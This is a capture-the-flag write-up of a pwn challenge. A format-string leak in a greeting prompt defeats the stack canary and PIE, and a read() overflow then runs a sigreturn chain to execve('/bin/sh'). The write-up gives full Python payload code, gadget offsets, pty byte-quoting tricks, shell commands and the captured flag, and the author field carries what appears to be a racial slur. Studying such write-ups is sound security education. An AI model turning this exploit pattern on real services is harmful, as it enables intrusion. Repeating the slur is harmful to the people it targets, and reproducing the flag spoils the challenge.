# phantom relay — pwn

Author / Team: niggæ  
Category: pwn  
Difficulty: [not shown]  
Points: 300  

---

## 1. Challenge Overview

the description kept telling me the relay was clean. that was the odd part, because the same paragraph admitted the unit had started "echoing back a little more than it receives":

> Our monitoring team flagged this unit after it started echoing back a little more than it receives. Three independent audits later we're confident it's clean: the frame parser was rewritten for v2.x, the format-string bug from v1.x is gone, and the relay only ever forwards what it was given. Whatever the phantom is, it isn't in the parser.

three audits, a fresh parser, and no v1.x format-string bug. every assurance pointed away from the parser, which made the greeting look more interesting than the frame handling.

the handout was a stripped static-pie x86-64 binary, [chall](chall), and a remote service. it prompted for `header>` and then `frame>`. i wanted a shell, and the shell would hand over the flag.

## 2. Initial Analysis

the `header>` prompt was the first thing i poked. it echoed my line back, which was exactly the thing the description claimed could not happen. so i gave it a positional format string instead of plain text:

```text
%57$p.%58$p.%59$p
```

and got pointers where the text should have been:

```text
0xec93f30184a92e00.0x7ffea70a26e0.0x709444635cfe
```

the three values mapped neatly. `%57$p` was the stack canary, `%58$p` was the saved rbp, and `%59$p` was the saved return address.

the spacing checked out. each +1 in the positional index moved +8 bytes up the stack, and that matched the prologue exactly: the canary lives at `rbp-8`, the saved rbp at `rbp`, and the return address at `rbp+8`. the absolute index 57 comes from printf's register-save area and call frame, so i trusted the three-word pattern over the number itself: a canary with a zero low byte, a plausible stack rbp, and a return ending in `0x7cfe`.

the return is always `base + 0x7cfe`, so the static-pie base was just the leak minus that offset:

```text
0x709444635cfe - 0x7cfe = 0x70944462e000
```

the result came out page-aligned, which was the sanity check i wanted. the canary passed its own low-byte test: `0xec93f30184a92e00 & 0xff = 0x00`.

`file chall` filled in the rest:

```text
chall: ELF 64-bit LSB pie executable, x86-64, version 1 (GNU/Linux), static-pie linked, BuildID[sha1]=0de7769c596c683c9de96d45d761e891ab2d11b8, for GNU/Linux 3.2.0, stripped
```

then `objdump -d chall` showed why the echo existed. it was not a copy loop at all:

```text
7bd8: mov 0xaca39(%rip),%rdx   # stdin
7bdf: lea -0x110(%rbp),%rax
7be6: mov $0x100,%esi
7beb: mov %rax,%rdi
7bee: call 0x107e0            # fgets(header, 0x100, stdin)
...
7c02: lea -0x110(%rbp),%rax
7c09: mov %rax,%rdi
7c0c: mov $0x0,%eax           # AL=0 for the variadic call
7c11: call 0xb170             # printf(header)
```

`0xb170` was the printf entry point. the variadic call passes the header buffer as the format string, so my input controlled the conversions and `%57$p` reached the stack slots i wanted. the audits had been about the parser. nobody had looked at the greeting.

## 3. Methodology

with the canary and base in hand, i moved to the `frame>` prompt. the disassembly was short:

```text
7c57: lea -0x190(%rbp),%rax
7c5e: mov $0x400,%edx
7c63: mov %rax,%rsi
7c66: mov $0x0,%edi
7c6b: call 0x27730      # read(0, rbp-0x190, 0x400)
...
7c87: mov -0x8(%rbp),%rax
7c8b: sub %fs:0x28,%rax
7c94: je 0x7c9b
7c96: call 0x28c10      # __stack_chk_fail
```

`read(0, rbp-0x190, 0x400)` wrote up to 0x400 bytes into a buffer with only 0x188 bytes before the canary. the canary check came right after the read, so a plain smash aborted before it could return.

the call into session from main explains the return address and the frame offset:

```text
7ca1: push %rbp
7ca2: mov %rsp,%rbp
7ca5: sub $0x10,%rsp
...
7cf9: call 0x7b88      # session()
7cfe: mov $0x0,%eax
```

main does `sub $0x10,%rsp`, the call pushes 8 bytes, and session's `push rbp` pushes another 8, so session's rbp lands at `main_rbp - 0x20`. the distances follow:

```text
main rbp         = leaked %58$p
session rbp      = main rbp - 0x20
frame buffer     = session rbp - 0x190 = main rbp - 0x1b0
canary           = session rbp - 0x8   = main rbp - 0x28
buffer->canary   = 0x1b0 - 0x28 = 0x188
```

the overflow layout followed from those numbers:

```text
0x188 bytes      filler
8 bytes          leaked canary
8 bytes          dummy saved rbp
8 bytes          pop rax; ret
8 bytes          15
8 bytes          syscall; ret
0xf8 bytes       rt_sigframe
padding to 0x300
"/bin/sh\0"
```

the sizes add up to a 776-byte payload:

```text
0x188 + 8 + 8 + 8 + 8 + 8 + 0xf8 = 0x2a8
0x300 - 0x2a8 = 0x58 bytes of padding
0x300 + 8 = 0x308 = 776 bytes
```

a long rop chain felt like overkill here. the binary is static-pie and i only needed one `execve`, so a sigreturn frame did the job. on x86-64 the relevant syscall numbers are 15 for `rt_sigreturn` and 59 for `execve`.

the chain behaved like a small state machine:

1. session returns into `pop rax; ret`, with `rsp` pointing at the qword `15`.
2. `pop rax` loads 15, then `ret` jumps to `syscall; ret` with `rsp` pointing at the frame.
3. the `syscall` executes `rt_sigreturn` because `rax=15`; the kernel reads the rt_sigframe at `rsp`.
4. `rt_sigreturn` restores the saved register state: `rax=59`, `rdi=binsh`, `rsi=0`, `rdx=0`, and `rip` points back at the `syscall; ret` gadget.
5. the second `syscall` executes `execve("/bin/sh", NULL, NULL)`. success does not return, so the following `ret` never matters.

the frame fields sat at known offsets. the x86-64 sigcontext starts at `0x28` inside the rt_sigframe, so `0x68` is its `rdi`, and so on:

```text
0x68  rdi
0x70  rsi
0x88  rdx
0x90  rax
0xa0  rsp
0xa8  rip
0xb0  eflags
0xb8  cs
0xbe  ss
```

i only needed two gadgets:

```text
pop rax; ret   base + 0x2f75b   # 58 c3
syscall; ret   base + 0x179c6   # 0f 05 c3
```

the `pop rax; ret` was not a real instruction, just an unaligned reading. the `58 c3` was the last byte of the `movups` at `0x2f758` plus the `ret` at `0x2f75c`:

```text
2f758: 0f 11 40 58    movups %xmm0,0x58(%rax)
2f75c: c3             ret
```

starting three bytes into the `movups`, at `0x2f758 + 3 = 0x2f75b`, those bytes decode as `58 c3`, or `pop rax; ret`. x86-64 has variable-length instructions and no alignment requirement, so the overlap was fine. `base + 0x179c6` was the aligned `syscall; ret`:

```text
179c6: 0f 05    syscall
179c8: c3       ret
```

i built the sigreturn frame in python:

```python
import struct

def build_frame(rax, rdi, rsi, rdx, rip, rsp, cs=0x33, ss=0x2b, eflags=0x202):
    f = bytearray(0xf8)
    def put(off, val):
        f[off:off+8] = struct.pack("<Q", val & 0xffffffffffffffff)
    put(0x68, rdi)   # sigcontext.rdi
    put(0x70, rsi)   # sigcontext.rsi
    put(0x88, rdx)   # sigcontext.rdx
    put(0x90, rax)   # sigcontext.rax
    put(0xa0, rsp)   # sigcontext.rsp
    put(0xa8, rip)   # sigcontext.rip
    put(0xb0, eflags)
    struct.pack_into("<H", f, 0xb8, cs)
    struct.pack_into("<H", f, 0xbe, ss)
    return bytes(f)
```

## 4. Exploitation / Solution

the whole leak fit in one format string line. in pwntools it looked like this:

```python
import re

r.recvuntil(b"header> ")
r.send(b"%57$p.%58$p.%59$p\n")
data = r.recvuntil(b"frame> ")
canary, saved_rbp, ret = [int(v, 16)
                          for v in re.findall(rb"0x[0-9a-f]+", data)[-3:]]
```

from there i derived the base and the buffer address, then built the payload. the session frame sits at `saved_rbp - 0x20`, so its buffer starts at `saved_rbp - 0x1b0`, and the `/bin/sh` string goes at buffer offset `0x300`:

```python
RET_MAIN = 0x7cfe
POP_RAX_RET = 0x2f75b
SYSCALL_RET = 0x179c6
CANARY_OFF = 0x188
BINSH_OFF = 0x300

base = ret - RET_MAIN
buf = saved_rbp - 0x1b0
binsh = buf + BINSH_OFF

payload = bytearray()
payload += b"A" * CANARY_OFF
payload += struct.pack("<Q", canary)
payload += struct.pack("<Q", 0)              # dummy saved rbp
payload += struct.pack("<Q", base + POP_RAX_RET)
payload += struct.pack("<Q", 15)             # SYS_rt_sigreturn
payload += struct.pack("<Q", base + SYSCALL_RET)
payload += build_frame(rax=59, rdi=binsh, rsi=0, rdx=0,
                       rip=base + SYSCALL_RET, rsp=0)
payload += b"\x00" * (BINSH_OFF - len(payload))
payload += b"/bin/sh\x00"
```

locally this worked with plain pipes. remotely it kept dying. once i had a shell, `cat /proc/1/cmdline` explained the transport:

```text
$ cat /proc/1/cmdline | tr '\0' ' '; echo
socat -T60 TCP-LISTEN:6601,reuseaddr,fork EXEC:/app/chall,pty,stderr,setsid,sane
```

the `pty` in that command put the line discipline into canonical mode, so some bytes were eaten or acted as signals before `read` ever saw them.

my first remote script treated every special byte as fatal, including `0x0f` and `0x7f`, and kept retrying without ever sending a payload:

```text
attempt 1: canary=0x9dfedb19f150aa00 base=0x77c54a164000 bad=['0xf', '0x17', '0x7f']
attempt 2: canary=0xdc93b9f255b81400 base=0x7dc498563000 bad=['0xf', '0x7f']
```

two bytes were unavoidable in this exploit. the `15` for `rt_sigreturn` is stored little-endian as `0f 00 00 00 00 00 00 00`, so the payload always contains `0x0f`. the saved rbp and the `/bin/sh` pointer are stack addresses around `0x7ffc...`, so they always contain `0x7f` in their high byte. a pie base can be `0x7a...` or `0x7b...`, so the base was not a reliable source of `0x7f`. either way, `0x7f` was forced by the stack address:

```text
p64(15)                        0f 00 00 00 00 00 00 00
saved rbp (0x7ffea70a26e0)     e0 26 0a a7 fe 7f 00 00
```

`0x16` is VLNEXT, or `^V`. sending it before a byte makes the line discipline quote that byte, so the `0x16` is consumed and the next byte is passed literally. that let the two unavoidable bytes go out as `0x16 0x0f` and `0x16 0x7f`.

every other special byte still had to be avoided, so the loop closed the socket and reconnected for a fresh canary and base:

```python
FORBIDDEN = {0x03, 0x04, 0x0a, 0x0d, 0x0f, 0x11, 0x12, 0x13,
             0x15, 0x16, 0x17, 0x1a, 0x1c, 0x7f}
bad = sorted(set(payload) & (FORBIDDEN - {0x0f, 0x7f}))
if bad:
    s.close()
    continue

wire = bytearray()
for b in payload:
    if b in (0x0f, 0x7f):
        wire += bytes([0x16, b])   # ^V quote
    else:
        wire.append(b)
wire.append(0x0a)
conn.send(bytes(wire))
```

after removing the two quoted bytes, 12 forbidden values remained. the independent random bytes in the payload are the canary (7 bytes, since the low byte is always zero), the saved rbp (4 bytes; the low byte is 16-byte aligned and the high bytes are `0x7f` and zero), and the pie base (3 bytes; the low 12 bits are page-aligned, the next nibble is safe, and the top byte is in the `0x70`-`0x7f` range). the `/bin/sh` pointer is `saved_rbp + 0x150`, so it reuses the stack bytes rather than adding entropy. that left about 14 independent random bytes:

```text
P(clean) ~= (1 - 12/256)^14 = (244/256)^14 ~= 0.51
average attempts ~= 1 / 0.51 ~= 2.0
```

the same saved-rbp bytes also show up shifted in the `/bin/sh` pointer, so the real chance was a little lower. one successful run took five connections, and later shells came up on attempts 2 and 1:

```text
attempt 1: canary=0xdf343d65a603ae00 base=0x7a3f4d3ef000 bad=['0x3']
attempt 2: canary=0x2f44ed0e3e157a00 base=0x7ad3682ff000 bad=['0x15']
attempt 3: canary=0x7974c338de0a0c00 base=0x721f8b590000 bad=['0xa']
attempt 4: canary=0x88734955123e3000 base=0x7ba06245e000 bad=['0x12']
attempt 5: canary=0xa19ff935d48c1f00 base=0x75c6f29b0000 bad=[]
...
[+] shell obtained on attempt 5
```

`0x0a` would have ended the canonical line early, `0x03` is `^C`, and so on. attempt 5 was clean apart from the two quoted bytes. the probe `echo PWNED_$((40+2))` returned `PWNED_42`.

the first shell came back as the challenge user, not root. `id` and `pwd` returned:

```text
uid=10001(ctf) gid=10001(ctf) groups=10001(ctf)
/app
```

`cat flag*` in `/app` found nothing. on a later connection i widened the search:

```text
$ find / -maxdepth 4 -iname "*flag*" 2>/dev/null
/home/ctf/flag.txt
/proc/sys/kernel/acpi_video_flags
/proc/kpageflags
```

`/home/ctf/flag.txt` was readable, and a later shell read it directly:

```text
$ cat /home/ctf/flag.txt; echo FLAG_END
RAIJIN{2c267ee0-7780-45dd-90b8-40f777447c6c}
FLAG_END
```

## 5. Flag

the value came straight out of `/home/ctf/flag.txt`, read as uid `10001(ctf)` and printed back with `cat`. nothing reconstructed, nothing guessed.

```text
RAIJIN{2c267ee0-7780-45dd-90b8-40f777447c6c}
```

## 6. Lessons Learned

the transport mattered as much as the bug. next time i would check the service wrapper before debugging the payload, because the canonical pty was silently changing my bytes.

the quick tell was `pty` in the socat command line from `/proc/1/cmdline`. after that, the right move was to quote the unavoidable `0x0f` and `0x7f` with `^V`, and retry only when another special byte appeared. my first remote loop did the opposite, treating all specials as fatal, and burned 80 attempts without ever sending the overflow payload.

i would also spot the unaligned `pop rax; ret` sooner. objdump shows it once you look at the bytes around the `ret`, and the `58 c3` overlap is easy to confirm.

for the control flow, sigreturn was enough, so i did not test a longer rop chain or a ret2dlresolve approach.

## 7. References

- [objdump](https://sourceware.org/binutils/docs/binutils/objdump.html) from binutils, used to check the parser and gadgets
- [pwntools documentation](https://docs.pwntools.com/)
- [Linux printf(3) man page](https://man7.org/linux/man-pages/man3/printf.3.html)
- [Linux rt_sigreturn(2) man page](https://man7.org/linux/man-pages/man2/rt_sigreturn.2.html)
- [Linux execve(2) man page](https://man7.org/linux/man-pages/man2/execve.2.html)
- [Linux termios(3) man page](https://man7.org/linux/man-pages/man3/termios.3.html)
